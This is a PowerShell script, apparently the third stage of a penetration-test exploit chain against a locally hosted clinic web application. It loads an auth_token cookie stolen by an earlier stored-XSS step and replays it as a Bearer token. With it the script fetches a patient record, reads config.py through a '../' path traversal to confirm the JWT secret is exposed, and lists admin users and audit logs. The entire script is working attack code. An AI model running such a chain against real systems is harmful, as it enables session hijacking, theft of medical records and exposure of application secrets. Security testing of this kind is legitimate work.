$ErrorActionPreference = 'Stop'
$base = 'http://localhost:5000/api'
$capture = 'docs/evidence/CHAIN-00/cookie-capture.local.txt'
if (-not (Test-Path -LiteralPath $capture)) {
  throw 'No local token capture found. Start local_catcher.py, create the XSS appointment with poc-api.ps1, then refresh the doctor dashboard.'
}
$cookie = (Get-Content -LiteralPath $capture -Raw).Trim()
if (-not $cookie.StartsWith('auth_token=')) { throw 'Capture file did not contain an auth_token cookie.' }
$token = $cookie.Substring('auth_token='.Length)
$headers = @{Authorization="Bearer $token"}
$record = Invoke-RestMethod "$base/records/1" -Headers $headers
$config = Invoke-WebRequest "$base/files/1?path=../config.py" -Headers $headers
$users = Invoke-RestMethod "$base/admin/users" -Headers $headers
$logs = Invoke-RestMethod "$base/admin/audit-logs" -Headers $headers
Write-Output "CHAIN STAGE 3: record patient_id=$($record.record.patient_id); internal_notes=$([bool]$record.record.internal_notes)"
Write-Output "CHAIN STAGE 3: config traversal HTTP $($config.StatusCode); JWT secret present=$($config.Content.Contains('clinic_dev_key'))"
Write-Output "CHAIN STAGE 3: admin users=$($users.users.Count); audit logs=$($logs.audit_logs.Count)"
